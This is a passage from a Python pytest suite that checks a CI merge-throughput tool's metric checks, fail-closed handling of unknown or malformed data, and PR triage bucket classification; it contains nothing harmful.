    base = {"items": [{"conflicting": False}] * 12, "total_count": 12}
    assert run_check("conflicts", json={**base, "read_ok": "UNKNOWN"}, max=5) == 2
    assert run_check("conflicts", json={**base, "read_ok": 1}, max=5) == 2
    assert run_check("conflicts", json={**base, "read_ok": True}, max=5) == 0


def test_durations_map_read_ok_sentinel_is_2():
    payload = {"durations_map": {"age_days": 3, "sampled_keys": 15, "tolerance": 0.5},
               "diverged": [], "read_ok": "UNKNOWN"}
    assert run_check("durations-map", json=payload, max_age_days=14) == 2


def test_durations_map_absent_divergence_is_2():
    payload = {"durations_map": {"age_days": 3, "sampled_keys": 15, "tolerance": 0.5},
               "read_ok": True}
    assert run_check("durations-map", json=payload, max_age_days=14) == 2


def test_durations_map_negative_age_is_2():
    payload = {"durations_map": {"age_days": -5, "sampled_keys": 15, "tolerance": 0.5},
               "diverged": [], "read_ok": True}
    assert run_check("durations-map", json=payload, max_age_days=14) == 2


def test_queue_eta_negative_eta_is_2():
    payload = {"items": [{"eta_minutes": -1}], "total_count": 1, "read_ok": True}
    assert run_check("queue-eta", json=payload, max=120, min_depth=1) == 2


def test_queue_eta_reconciliation_is_exact():
    # A 1-minute mismatch must not be waved through by a loose tolerance.
    payload = {"items": [{"eta_minutes": 1201}], "total_count": 1,
               "read_ok": True, "max_eta_minutes": 1200}
    assert run_check("queue-eta", json=payload, max=99999, min_depth=1) == 2


def test_batch_size_event_count_must_reconcile():
    payload = {"events": 100, "batch_sizes": [2], "max_batch_size": 2,
               "verified_at": NOW}
    assert run_check("batch-size", json=payload, min=2, min_depth=1,
                     require_fresh=True) == 2


def test_batch_size_negative_entry_is_2():
    payload = {"events": 1, "batch_sizes": [-1], "max_batch_size": -1,
               "verified_at": NOW}
    assert run_check("batch-size", json=payload, min=2, min_depth=1,
                     require_fresh=True) == 2


@pytest.mark.parametrize("field", [
    "queued", "in_progress", "oldest_minutes",
    "capacity_at_first_failure", "configured_max_parallel_checks",
])
def test_capacity_each_field_rejects_negative(field):
    payload = {"queued": 1, "in_progress": 1, "oldest_minutes": 60,
               "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5}
    payload[field] = -1
    assert run_check("capacity", json=payload, max_oldest_minutes=120) == 2


def test_shard_balance_negative_imbalance_is_2():
    payload = {"shard_imbalance_minutes": -5,
               "legs": {"a": {"conclusion": "success"},
                        "b": {"conclusion": "success"}}}
    assert run_check("shard-balance", json=payload, max=3) == 2


def test_cycle_negative_duration_is_not_qualifying():
    runs = [{"duration_minutes": d, "heavy_leg_conclusion": "success"}
            for d in (100, 1, -100, -100)]
    assert run_check("cycle", json={"runs": runs}, max=30, min_depth=4) == 2


def test_gap_reconciliation_tolerance_is_pinned():
    # ceiling 350 / observed 100 = 3.5; a value of 2.0 is 43% off ⇒ 2.
    payload = _gap_payload()
    payload["gap"]["value"] = 2.0
    payload["gap"]["terms"]["ceiling"]["value"] = 350
    payload["gap"]["terms"]["observed"]["value"] = 100
    assert run_check("gap", json=payload, max=2) == 2


def test_gap_non_positive_observed_is_2():
    payload = _gap_payload()
    payload["gap"]["terms"]["observed"]["value"] = -50
    payload["gap"]["value"] = -2
    assert run_check("gap", json=payload, max=2) == 2


def test_gap_every_term_needs_a_source():
    payload = _gap_payload()
    del payload["gap"]["terms"]["effective_batch"]["source"]
    assert run_check("gap", json=payload, max=2) == 2


def test_gap_unknown_source_sentinel_is_2():
    payload = _gap_payload()
    payload["gap"]["terms"]["effective_batch"]["source"] = mt.UNKNOWN
    assert run_check("gap", json=payload, max=2) == 2


def test_no_languish_unknown_superseded_by_keeps_row_active():
    items = [{"number": i, "classification": "open", "moved_in_window": False,
              "superseded_by": mt.UNKNOWN} for i in range(12)]
    payload = {"items": items, "total_count": 12, "read_ok": True,
               "window_days": 7}
    assert run_check("no-languish", json=payload, exclude=["superseded_by"],
                     require_complete=True) == 1


def test_no_languish_non_string_superseded_by_is_2():
    items = [{"number": i, "classification": "open", "moved_in_window": True}
             for i in range(11)]
    items.append({"number": 11, "moved_in_window": False, "superseded_by": 123})
    payload = {"items": items, "total_count": 12, "read_ok": True}
    assert run_check("no-languish", json=payload, exclude=["superseded_by"],
                     require_complete=True) == 2


def test_main_gate_boolean_total_count_is_2():
    payload = {"required": ["a"], "check_runs": [_gcheck("a", "success")],
               "total_count": True}
    assert run_check("main-gate", json=payload, strict=True) == 2


def test_assert_queue_head_unknown_sentinel_is_2():
    payload = {"queue_head": mt.UNKNOWN, "required": ["a"], "names": ["a"]}
    assert run_check("assert-queue-head-checks", json=payload) == 2


def test_payload_from_input_keeps_a_whole_gap_record():
    record = {"gap": {"value": 2.0, "terms": {}}}
    assert mt._payload_from_input(record, "gap") == record


def test_payload_from_input_unwraps_a_check_map():
    record = {"drain-rate": {"merges_per_hour": 12.5}}
    assert mt._payload_from_input(record, "drain-rate") == {"merges_per_hour": 12.5}


def test_fast_files_collector_grades_the_declared_manifest(tmp_path, monkeypatch):
    """The collector must ask the DECLARED manifest, not the derived one.

    Read-time derivation puts every existing non-lane file into `core`, so a
    collector that loads with the default `derive=True` reports `[]` even when
    an on-disk test file is declared nowhere. Point `REPO`, the selection
    manifest AND `cs.TESTS_DIR` at a fixture with one unlisted test file:
    derivation walks `cs.TESTS_DIR`, so without that third patch the fixture's
    unlisted file is invisible to the mutant and the assertion stays green
    (#2876 review F1).
    """
    import sys as _sys

    from tools import ci_selection as cs

    tests = tmp_path / "tests"
    tests.mkdir()
    (tests / "test_known.py").write_text("")
    (tests / "test_unlisted.py").write_text("")
    manifest_file = tmp_path / "ci-surfaces.yml"
    manifest_file.write_text("surfaces:\n  core:\n  - test_known.py\n")
    monkeypatch.setattr(mt, "REPO", tmp_path)
    monkeypatch.setattr(cs, "MANIFEST", manifest_file)
    monkeypatch.setattr(cs, "TESTS_DIR", tests)
    monkeypatch.setitem(_sys.modules, "ci_selection", cs)
    collect = mt.collect_fast_files_unclassified()
    assert collect["fast_files_unclassified"] == ["test_unlisted.py"], collect


def test_cli_each_numeric_flag_refuses_on_a_real_payload(tmp_path):
    rec = tmp_path / "rec.json"
    rec.write_text(_json.dumps({
        "runs": [{"duration_minutes": 1, "heavy_leg_conclusion": "success"}],
        "events": 1, "batch_sizes": [2], "max_batch_size": 2,
        "pr": 5, "entered_queue": True, "trigger": "auto_merge_conditions",
        "verified_at": NOW}))
    for flag, value in (("--min-depth", "abc"), ("--pr", "abc"),
                        ("--max", "abc"), ("--max-oldest-minutes", "abc")):
        out = _run_cli("check", "cycle", flag, value, "--input", str(rec))
        assert out.returncode == 2, (flag, out.stdout + out.stderr)
        assert flag in out.stderr


# ---------------------------------------------------------------------------
# Round-7 hardening: pin constants, near-miss tolerances, sentinel coverage.
# ---------------------------------------------------------------------------

def test_committed_constants_are_pinned():
    assert mt.MIN_OPEN_PR_POPULATION == 10
    assert mt.DEFAULT_RECORD_WINDOW_DAYS == 7
    assert mt.M4_RECORD_WINDOW_DAYS == 14
    assert mt.GAP_VALUE_TOLERANCE == 0.10
    assert mt.CEILING_TOLERANCE == 0.10
    assert mt.CEILING_MAX == 200000
    assert mt.HARD_MAX_SWEEP_CONCURRENCY == 8


def test_min_population_can_only_raise_the_committed_floor():
    nine = {"items": [{"number": i, "conflicting": False} for i in range(9)],
            "total_count": 9, "read_ok": True}
    ten = {"items": [{"number": i, "conflicting": False} for i in range(10)],
           "total_count": 10, "read_ok": True}
    assert run_check("conflicts", json=nine, max=5) == 2
    assert run_check("conflicts", json=nine, max=5, min_population=1) == 2
    assert run_check("conflicts", json=ten, max=5) == 0


def test_freshness_window_is_bounded_not_a_band():
    # 20 days is inside the mutated windows but outside both committed windows.
    capacity = {"queued": 1, "in_progress": 1, "oldest_minutes": 60,
                "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
                "records": {f: {"verified_at": _iso(20)}
                            for f in mt._CAPACITY_FRESH_FIELDS}}
    assert run_check("capacity", json=capacity, min_headroom=1,
                     require_fresh=True) == 2
    drain = {"merges_per_hour": 12.5, "merges": 300, "window_hours": 24,
             "verified_at": _iso(8)}
    assert run_check("drain-rate", json=drain, min=12, require_fresh=True) == 2


def test_committed_default_thresholds_are_used():
    six = {"items": [{"number": i, "conflicting": i < 6} for i in range(12)],
           "total_count": 12, "read_ok": True}
    assert run_check("conflicts", json=six) == 1
    assert run_check("fast-files-unclassified",
                     json={"fast_files_unclassified": ["test_x.py"]}) == 1


def test_incomplete_results_sentinel_is_not_complete():
    conflicts = {"items": [{"number": i, "conflicting": False} for i in range(12)],
                 "total_count": 12, "read_ok": True, "incomplete_results": "true"}
    assert run_check("conflicts", json=conflicts, max=5) == 2
    assert run_check("conflicts", json={**conflicts, "incomplete_results": 1},
                     max=5) == 2
    assert run_check("conflicts", json={**conflicts, "incomplete_results": False},
                     max=5) == 0
    dm = {"durations_map": {"age_days": 1, "sampled_keys": 15, "tolerance": 0.5},
          "diverged": [], "read_ok": True, "incomplete_results": True}
    assert run_check("durations-map", json=dm, max_age_days=14) == 2


def test_partial_pagination_is_unconditional_with_a_valid_population():
    base = {"items": [{"number": i, "conflicting": False} for i in range(12)],
            "total_count": 12, "read_ok": True}
    assert run_check("conflicts", json={**base, "incomplete_results": True},
                     max=5) == 2
    rows = [{"number": i, "classification": "open", "moved_in_window": True}
            for i in range(12)]
    assert run_check("no-languish", json={"items": rows, "total_count": 12,
                                          "read_ok": True,
                                          "incomplete_results": True},
                     exclude=[], require_complete=True) == 2


def test_read_ok_strict_for_queue_eta_and_no_languish():
    eta = {"items": [{"eta_minutes": 10}], "total_count": 1, "read_ok": 1}
    assert run_check("queue-eta", json=eta, max=120, min_depth=1) == 2
    rows = [{"number": i, "classification": "open", "moved_in_window": True}
            for i in range(12)]
    assert run_check("no-languish", json={"items": rows, "total_count": 12,
                                          "read_ok": 1},
                     exclude=[], require_complete=True) == 2


def test_reconciliation_near_misses_are_refused():
    # batch: claimed 2 over [1]
    assert run_check("batch-size", json={"events": 1, "batch_sizes": [1],
                                         "max_batch_size": 2, "verified_at": NOW},
                     min=2, min_depth=1, require_fresh=True) == 2
    # cycle: median off by one minute
    runs = [{"duration_minutes": 37, "heavy_leg_conclusion": "success"}
            for _ in range(5)]
    assert run_check("cycle", json={"runs": runs, "median_minutes": 36},
                     max=30, min_depth=5) == 2
    # gap: 15% off the derived ratio
    p = _gap_payload(2.0)
    p["gap"]["value"] = 2.3
    assert run_check("gap", json=p, max=2) == 2


def test_or_artifact_tolerance_is_bounded(tmp_path):
    text = ARTIFACT.replace("ceiling_prs_per_day: 234", "ceiling_prs_per_day: 280")
    path = _artifact(tmp_path, text)
    assert run_check("prs-per-day", json=_ceiling_payload(100), min=200,
                     or_artifact=f"{path}#ceiling") == 2


def test_fast_files_collector_errors_fail_closed(monkeypatch):
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: None)
    import ci_selection as cs
    monkeypatch.setattr(cs, "load_manifest",
                        lambda *a, **k: (_ for _ in ()).throw(RuntimeError("boom")))
    out = mt.collect_fast_files_unclassified()
    assert out == {}
    assert run_check("fast-files-unclassified", json=out, max=0) == 2


def test_batch_size_empty_window_without_events_is_2():
    payload = {"events": 0, "batch_sizes": [], "max_batch_size": 1,
               "verified_at": NOW}
    assert run_check("batch-size", json=payload, min=2, require_fresh=True) == 2


def test_collect_conflicts_retains_unprobed_prs(monkeypatch):
    monkeypatch.setattr(mt, "_gh_api", lambda *a, **k: [
        {"number": 1, "head": {"sha": "a", "ref": "b1"}},
        {"number": 2, "head": {}},
    ])
    monkeypatch.setattr(mt, "live_main_sha", lambda: "sha")
    monkeypatch.setattr(mt, "merge_tree_conflict", lambda *a, **k: False)
    monkeypatch.setattr(mt, "_ensure_object", lambda sha: None)
    out = mt.collect_conflicts(bound=1)
    assert out["total_count"] == 2
    assert out["items"][1]["unknown"] is True


# ---------------------------------------------------------------------------
# Round-8 hardening: close the mutations that survived the round-7 suite.
# ---------------------------------------------------------------------------

def test_parallelism_headroom_rejects_negative_fields():
    ok = {"capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
          "records": _cap_records()}
    for bad in ({"capacity_at_first_failure": -1},
                {"configured_max_parallel_checks": -1},
                {"capacity_at_first_failure": -1,
                 "configured_max_parallel_checks": -5}):
        assert run_check("parallelism-headroom", json={**ok, **bad},
                         require_fresh=True) == 2, bad


def test_sweep_concurrency_hard_ceiling_is_8(monkeypatch):
    monkeypatch.setattr(mt.os, "cpu_count", lambda: 32)
    monkeypatch.delenv("MERGE_THROUGHPUT_MAX_CONCURRENCY", raising=False)
    with pytest.raises(SystemExit):
        mt.validate_sweep_concurrency(9)


def test_or_artifact_ceiling_above_the_committed_range_is_2(tmp_path):
    text = ("## ceiling\nceiling_prs_per_day: 300000\n"
            "ceiling_source: effective_parallel,effective_batch,cycle_minutes\n")
    payload = {"prs_per_day": 100, "gap": {"terms": {
        "effective_parallel": {"value": 100, "source": "M3"},
        "effective_batch": {"value": 10, "source": "M5"},
        "cycle_minutes": {"value": 4.8, "source": "M2"}}}}
    assert run_check("prs-per-day", json=payload, min=200,
                     or_artifact=f"{_artifact(tmp_path, text)}#ceiling") == 2


def test_gap_non_positive_ceiling_is_2(gap_repo):
    p = _gap_payload(2.0)
    p["gap"]["terms"]["ceiling"]["value"] = 0
    p["gap"]["value"] = 0
    assert run_check("gap", json=p, max=2) == 2


def test_gap_missing_named_term_is_2(gap_repo):
    p = _gap_payload()
    got = p["gap"]["terms"].pop("wait")
    p["gap"]["terms"]["x1"] = got
    assert run_check("gap", json=p, max=2) == 2


def test_capacity_require_complete_reconciles_population():
    ok = {"queued": 1, "in_progress": 1, "oldest_minutes": 60,
          "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
          "items": [{"id": 1}], "total_count": 1, "records": _cap_records()}
    assert run_check("capacity", json=dict(ok, total_count=3),
                     require_complete=True) == 2


def test_capacity_fresh_string_record_is_age_checked(tmp_path, monkeypatch):
    (tmp_path / "rec.json").write_text(_json.dumps({"verified_at": _iso(30)}))
    monkeypatch.setattr(mt, "REPO", tmp_path)
    payload = {"queued": 1, "in_progress": 1, "oldest_minutes": 60,
               "capacity_at_first_failure": 8, "configured_max_parallel_checks": 5,
               "records": {f: "rec.json" for f in mt._CAPACITY_FRESH_FIELDS}}
    assert run_check("capacity", json=payload, min_headroom=1,
                     require_fresh=True) == 2


def test_merge_tree_error_is_unknown(monkeypatch):
    def fake_run(cmd, **kw):
        if "rev-parse" in cmd:
            return SimpleNamespace(returncode=0, stdout="x", stderr="")
        return SimpleNamespace(returncode=2, stdout="", stderr="fatal")

    monkeypatch.setattr(mt.subprocess, "run", fake_run)
    assert mt.merge_tree_conflict(Path("."), "origin/main", "origin/x") is mt.UNKNOWN


def test_gap_malformed_and_non_numeric_terms_are_2(gap_repo):
    p = _gap_payload()
    p["gap"]["terms"]["wait"] = None
    assert run_check("gap", json=p, max=2) == 2
    p = _gap_payload()
    p["gap"]["terms"]["wait"]["value"] = mt.UNKNOWN
    assert run_check("gap", json=p, max=2) == 2


def test_attribution_rejects_non_boolean_main_red():
    ok = {"pr": 5, "main_red": False, "culprit_sha": "a" * 40}
    assert run_check("attribution", json=dict(ok, main_red="yes"), pr=5, max=5) == 2


def test_conflicts_and_no_languish_reconcile_without_require_complete():
    mismatch = {"items": [{"number": i, "conflicting": False} for i in range(12)],
                "total_count": 10, "read_ok": True}
    assert run_check("conflicts", json=mismatch, max=5) == 2
    rows = {"items": [{"number": i, "classification": "open", "moved_in_window": True}
                      for i in range(12)], "total_count": 10, "read_ok": True}
    assert run_check("no-languish", json=rows, exclude=[]) == 2


def test_require_fresh_is_refused_where_no_freshness_test_exists():
    for name, payload, opts in (
        ("queue-eta", {"items": [{"eta_minutes": 10}], "total_count": 1,
                       "read_ok": True}, {"max": 120, "min_depth": 1}),
        ("prs-per-day", {"prs_per_day": 250,
                         "verified_at": "2020-01-01T00:00:00Z"}, {"min": 200}),
        ("conflicts", {"items": [{"number": i, "conflicting": False}
                                 for i in range(12)],
                       "total_count": 12, "read_ok": True}, {"max": 5}),
    ):
        assert run_check(name, json=payload, require_fresh=True, **opts) == 2, name


def test_sha_sentinels_never_bind_a_head():
    runs = [{"name": "a", "status": "completed", "conclusion": "success", "id": 1,
             "details_url": "x/1", "app": {"slug": "g"}, "workflow": "w"}]
    assert run_check("main-gate", json={
        "check_runs": runs, "total_count": 1, "required": ["a"],
        "sha": mt.UNKNOWN, "live_main_sha": mt.UNKNOWN},
        strict=True, require_fresh=True) == 2
    assert run_check("queue-entry", json={
        "pr": 5, "entered_queue": True, "trigger": "auto_merge_conditions",
        "head_sha": mt.UNKNOWN, "run_sha": mt.UNKNOWN,
        "verified_at": NOW}, pr=5, require_fresh=True) == 2


def test_duplicate_check_run_ids_are_unknown():
    def run(conclusion, ident):
        return {"name": "a", "status": "completed", "conclusion": conclusion,
                "id": ident, "details_url": f"x/{ident}", "app": {"slug": "g"},
                "workflow": "w"}

    assert mt.verdict_from_check_runs([run("success", 7), run("failure", 7)]) == mt.UNKNOWN
    assert mt.mergify_mergeable([run("failure", 7), run("success", 7)]) == mt.UNKNOWN


def test_report_does_not_launder_a_failed_collector(monkeypatch):
    for fn in ("collect_conflicts", "collect_fast_files_unclassified",
               "api_main_sha", "fetch_check_runs"):
        monkeypatch.setattr(mt, fn, lambda *a, **k: {})
    monkeypatch.setattr(mt, "live_main_sha", lambda *a, **k: mt.UNKNOWN)
    # Task 4b: the shard/durations collectors are live reads too, so a failed
    # one must stay UNKNOWN and must not be laundered.
    monkeypatch.setattr(mt, "collect_shard_balance", lambda *a, **k: {})
    monkeypatch.setattr(mt, "collect_durations_map", lambda *a, **k: {})
    report = mt.build_report(fixture=None)
    assert report["fast_files_unclassified"] is mt.UNKNOWN
    assert report["durations_map"]["sampled_keys"] is mt.UNKNOWN
    assert report["shard_imbalance_minutes"] is mt.UNKNOWN
    # #6135: the newly surfaced critical-path metric must not be laundered
    # either — a failed collector leaves it UNKNOWN, not 0.
    assert report["max_shard_minutes"] is mt.UNKNOWN
    assert report["shard_count"] is mt.UNKNOWN
    assert report["legs"] is mt.UNKNOWN
    assert report["diverged"] is None


# ---------------------------------------------------------------------------
# Round-9: S4's disjunction, its freshness clause, Task 5's `bucket` schema.
# ---------------------------------------------------------------------------

def test_prs_per_day_threshold_is_a_real_disjunct(tmp_path):
    # S4: "passes on the threshold OR a typed INTEGER ceiling". With the
    # threshold met the artifact is not required, and an unreadable one must not
    # turn a met outcome into a miss.
    assert run_check("prs-per-day", json={"prs_per_day": 300}, min=200,
                     or_artifact=f"{tmp_path / 'nope.md'}#ceiling") == 0
    assert run_check("prs-per-day", json={"prs_per_day": 150}, min=200,
                     or_artifact=f"{tmp_path / 'nope.md'}#ceiling") == 2


def test_prs_per_day_requires_a_fresh_snapshot(tmp_path):
    path = _artifact(tmp_path, ARTIFACT)
    assert run_check("prs-per-day", json={"prs_per_day": 250}, min=200,
                     require_fresh=True) == 2
    assert run_check("prs-per-day",
                     json={"prs_per_day": 250, "verified_at": NOW}, min=200,
                     require_fresh=True) == 0
    assert run_check("prs-per-day",
                     json={"prs_per_day": 250, "verified_at": _iso(30)}, min=200,
                     require_fresh=True) == 2
    # Below the threshold the ceiling branch decides, and its stamp must be fresh.
    assert run_check("prs-per-day", json=_ceiling_payload(10), min=200,
                     or_artifact=f"{path}#ceiling", require_fresh=True) == 2


def test_no_languish_excludes_task_5_buckets():
    rows = [{"number": i, "bucket": "hard_stop", "draft": False,
             "hard_stop": True, "terminal_decision": False,
             "conflict": False, "superseded_by": None,
             "moved_in_window": False} for i in range(12)]
    assert run_check("no-languish", json={"items": rows, "total_count": 12,
                                          "read_ok": True, "window_days": 7},
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"],
                     require_complete=True) == 2
    rows = [{"number": i, "bucket": "eligible", "draft": False,
             "hard_stop": False, "terminal_decision": False,
             "conflict": False, "surface_evidence": FRESH_EVIDENCE,
             "moved_in_window": True} for i in range(12)]
    assert run_check("no-languish", json={"items": rows, "total_count": 12,
                                          "read_ok": True, "window_days": 7},
                     exclude=["hard_stop", "terminal_decision", "draft",
                              "superseded_by"],
                     require_complete=True) == 0
    bad = [{"number": i, "bucket": 3, "moved_in_window": True} for i in range(12)]
    assert run_check("no-languish", json={"items": bad, "total_count": 12,
                                          "read_ok": True, "window_days": 7},
                     exclude=[], require_complete=True) == 2


def test_queue_entry_unknown_trigger_is_unknown_not_a_miss():
    base = {"pr": 5, "entered_queue": True, "verified_at": NOW}
    assert run_check("queue-entry", json={**base, "trigger": mt.UNKNOWN},
                     pr=5) == 2
    assert run_check("queue-entry", json={**base, "trigger": "manual"},
                     pr=5) == 1


# ---------------------------------------------------------------------------
# Round-10: the documented `python3` invocation, and an observed `false`.
# ---------------------------------------------------------------------------

@pytest.mark.skipif(not Path("/usr/bin/python3").exists(),
                    reason="no system python3 to mirror the plan's command")
def test_tool_runs_under_the_documented_system_python3():
    """Every §11 criterion is written `python3 tools/merge_throughput.py …`.

    A crash at import exits 1 — the contract's MISS — so an interpreter the
    tool cannot import is a fabricated red, not an error. The tool must not
    require an interpreter newer than the one the plan's commands use.
    """
    result = subprocess.run(
        ["/usr/bin/python3", str(ROOT / "tools" / "merge_throughput.py"),
         "check", "capacity"],
        capture_output=True, text=True, cwd=ROOT,
    )
    assert result.returncode == 2, result.stderr
    assert "ImportError" not in result.stderr
    assert "Traceback" not in result.stderr


def test_queue_entry_observed_false_is_a_miss():
    base = {"pr": 5, "trigger": "auto_merge_conditions", "verified_at": NOW}
    assert run_check("queue-entry", json={**base, "entered_queue": False},
                     pr=5) == 1
    assert run_check("queue-entry", json={**base, "entered_queue": "false"},
                     pr=5) == 2


# ---------------------------------------------------------------------------
# Task 5 — eligibility triage (plan §10 Task 5): ordered buckets, owners, no
# mutation. The acceptance criteria are: exactly the schema keys; `bucket` is
# FIRST-MATCH-WINS; the boolean columns are INDEPENDENT; `owner` is never the
# PR author; counts reconcile; `--triage` issues no mutating request.
# ---------------------------------------------------------------------------

WORKLIST_JSON = ROOT / "docs" / "ci" / "triage" / "2026-09-27-eligible-worklist.json"
OWNER_EVIDENCE_JSON = ROOT / "docs" / "ci" / "triage" / "owner-evidence.json"
NO_LANG_JSON = ROOT / "docs" / "ci" / "triage" / "2026-09-27-no-languish.json"


def _pr(number=1, title="a (#2)", draft=False, branch="fix/2-a", body=""):
    return {"number": number, "title": title, "draft": draft,
            "head": {"ref": branch}, "body": body}


#: Canonical `surface_evidence` strings, exactly as the live collector emits
#: them. A row is only clean when its OWN evidence re-derives its bucket.
FRESH_EVIDENCE = "verdict=GREEN; stale=0; produced=2026-09-27T00:00:00Z"
STALE_EVIDENCE = ("verdict=GREEN; stale=1; produced=2026-09-25T00:00:00Z; "
                  "base_red_started=2026-09-27T10:45:26Z; red=test (b)")
MERGE_REF_EVIDENCE = ("verdict=GREEN; stale=1; produced=2026-09-27T09:00:00Z; "
                      "merge_ref_base=" + "a" * 40 + "; base_head=" + "b" * 40)
RED_EVIDENCE = "verdict=RED; reds=python-ci-gate"
PENDING_EVIDENCE = "verdict=PENDING; pending=2"


def _row(pr, *, surface=mt.SURFACE_GREEN, stale=False, evidence=FRESH_EVIDENCE,
         **kw):
    """A row with the surface dimension supplied the way the live reader does."""
    return mt.build_triage_row(pr, surface=surface, stale=stale,
                               surface_evidence=evidence, **kw)


def test_triage_schema_keys_are_exact():
    row = _row(_pr(), conflict=False)
    assert set(row) == set(mt.TRIAGE_SCHEMA_KEYS)
    assert tuple(mt.TRIAGE_SCHEMA_KEYS) == (
        "number", "bucket", "eligible", "conflict", "conflicted_paths",
        "superseded_by", "surface_evidence", "draft", "hard_stop",
        "terminal_decision", "owner", "owner_evidence", "owning_issue")


def test_triage_unobserved_is_unknown_never_eligible():
    row = mt.build_triage_row(_pr(), conflict=mt.UNKNOWN)
    assert row["conflict"] == mt.UNKNOWN
    assert row["bucket"] == mt.UNKNOWN    # an unobserved conflict cannot read clean
    assert row["eligible"] == mt.UNKNOWN
    assert row["draft"] is False          # an OBSERVED column stays observed
    # An OBSERVED-clean conflict with an UNOBSERVED surface is also UNKNOWN: a
    # clean merge is not a green surface, and green alone is not sufficient.
    assert mt.build_triage_row(_pr(), conflict=False)["bucket"] == mt.UNKNOWN
    assert mt.classify_bucket(1, draft=False, conflict=False) == mt.UNKNOWN
    assert mt.classify_bucket(1, draft=False, conflict=False,
                              surface=mt.SURFACE_GREEN) == mt.UNKNOWN
    assert mt.classify_bucket(1, draft=False, conflict=False,
                              surface=mt.SURFACE_GREEN,
                              stale=mt.UNKNOWN) == mt.UNKNOWN


@pytest.mark.parametrize("number,expected", [
    (5136, "hard_stop"), (5461, "hard_stop"), (5465, "hard_stop"),
    (5467, "hard_stop"), (5468, "hard_stop"),
    (5285, "terminal_decision"), (4963, "terminal_decision"),
    (5190, "dead_weight"), (5453, "dead_weight"), (5455, "dead_weight"),
    (5460, "draft"),
])
def test_named_dispositions_win_the_first_match(number, expected):
    # Every named PR is deliberately ALSO a draft and conflicted; the named
    # disposition must win, which is exactly why the buckets are ordered.
    row = mt.build_triage_row(
        _pr(number=number, draft=True, branch=f"fix/{number}-x"), conflict=True)
    assert row["bucket"] == expected
    assert row["eligible"] is False
    assert row["draft"] is True                 # the boolean is independent
    assert row["hard_stop"] is (expected == "hard_stop")
    assert row["terminal_decision"] is (expected == "terminal_decision")


def test_draft_beats_conflicting_and_conflict_beats_eligible():
    assert mt.classify_bucket(9999, draft=True, conflict=True) == "draft"
    assert mt.classify_bucket(9999, draft=False, conflict=True) == "conflicting"
    assert mt.classify_bucket(9999, draft=False, conflict=False,
                              surface=mt.SURFACE_GREEN,
                              stale=False) == "eligible"


def test_surface_verdict_selects_the_rail_refusal_class():
    """The rail's three refusal classes map to three buckets, in order.

    (a) ACCEPT -> `eligible`; (b) BLOCK -> `blocked` (the PR's OWN tree fails
    — the correct refusal, not a bug); (c) RE-MEASURE -> `re_measure` (a GREEN
    surface a base red started after). The `stale` verdict is what separates
    (a) from (c), so a green surface without it is never a bucket.
    """
    assert mt.classify_bucket(1, draft=False, conflict=False,
                              surface=mt.SURFACE_GREEN, stale=False) == "eligible"
    assert mt.classify_bucket(1, draft=False, conflict=False,
                              surface=mt.SURFACE_GREEN, stale=True) == "re_measure"
    for verdict in (mt.SURFACE_RED, mt.SURFACE_PENDING):
        assert mt.classify_bucket(1, draft=False, conflict=False,
                                  surface=verdict, stale=False) == "blocked"
        # A `stale` verdict is meaningless for a non-green surface and must not
        # turn BLOCK into RE-MEASURE.
        assert mt.classify_bucket(1, draft=False, conflict=False,
                                  surface=verdict, stale=True) == "blocked"
    # The named/draft/conflicting dispositions still WIN over the surface.
    assert mt.classify_bucket(5136, draft=False, conflict=False,
                              surface=mt.SURFACE_RED, stale=False) == "hard_stop"
    assert mt.classify_bucket(1, draft=True, conflict=False,
                              surface=mt.SURFACE_RED, stale=False) == "draft"
    assert mt.classify_bucket(1, draft=False, conflict=True,
                              surface=mt.SURFACE_GREEN, stale=True) == "conflicting"


# ---------------------------------------------------------------------------
# The evaluated-tree surface: the rail's §4.5/§4.6/§4.7, observed.
# ---------------------------------------------------------------------------

def _cr(number, name, conclusion, *, status="completed", app="github-actions",
        rid=None, started="2026-09-27T10:00:00Z",
        completed="2026-09-27T10:05:00Z", html_url=""):
    return {"id": rid if rid is not None else number, "name": name,
            "status": status, "conclusion": conclusion, "app": {"slug": app},
            "started_at": started, "completed_at": completed,
            "html_url": html_url}


def test_surface_probe_newest_attempt_per_app_name_decides():
    """A re-run leaves the OLD failing run beside the new one: only the newest
    attempt may decide, or the tool reports a red GitHub itself shows green."""
    verdict, anchor, reds, pending = mt.classify_surface_runs([
        _cr(1, "python-ci-gate", "failure"),
        _cr(2, "python-ci-gate", "success", completed="2026-09-27T10:35:00Z"),
    ])
    assert verdict == mt.SURFACE_GREEN
    assert reds == [] and pending == 0
    assert anchor == "2026-09-27T10:35:00Z"


def test_surface_probe_newest_attempt_is_by_id_not_by_timestamp():
    """`id` decides the newest attempt — NOT a timestamp.

    GitHub does not guarantee that a re-run's `completed_at` is later than the
    run it supersedes (a re-run can complete quickly while the superseded run
    was long, and a re-run's start is recorded for the WHOLE attempt). If
    ordering were timestamp-primary, an OLDER id carrying a later timestamp
    would win and a genuine red would be dropped — the false GREEN this
    grouping exists to prevent. Here the newer id is the RED, so an
    id-primary read must report RED and a timestamp-primary read would not.
    """
    verdict, _anchor, reds, _pending = mt.classify_surface_runs([
        _cr(1, "python-ci-gate", "success",
            started="2026-09-27T09:00:00Z",
            completed="2026-09-27T12:00:00Z"),
        _cr(2, "python-ci-gate", "failure",
            started="2026-09-27T09:30:00Z",
            completed="2026-09-27T11:00:00Z"),
    ])
    assert verdict == mt.SURFACE_RED
    assert reds == [("python-ci-gate", "2026-09-27T09:30:00Z")]


def test_surface_probe_unknown_conclusion_is_red():
    verdict, _anchor, reds, _pending = mt.classify_surface_runs([
        _cr(1, "mystery", "weird_new")])
    assert verdict == mt.SURFACE_RED
    assert reds == [("mystery", "2026-09-27T10:00:00Z")]


def test_surface_probe_in_flight_is_pending_not_red():
    verdict, _anchor, reds, pending = mt.classify_surface_runs([
        _cr(1, "test (a)", None, status="in_progress", completed=None)])
    assert verdict == mt.SURFACE_PENDING
    assert reds == [] and pending == 1


def test_surface_probe_empty_surface_is_unknown():
    assert mt.classify_surface_runs([])[0] == mt.UNKNOWN
    assert mt.classify_surface_runs("not-a-list")[0] == mt.UNKNOWN


def test_surface_probe_unorderable_group_is_unknown_not_green():
    """A partial order is not an order — list order must not decide newest."""
    assert mt.classify_surface_runs([
        _cr(1, "x", "failure", rid=0),
        _cr(2, "x", "success", rid=0)])[0] == mt.UNKNOWN
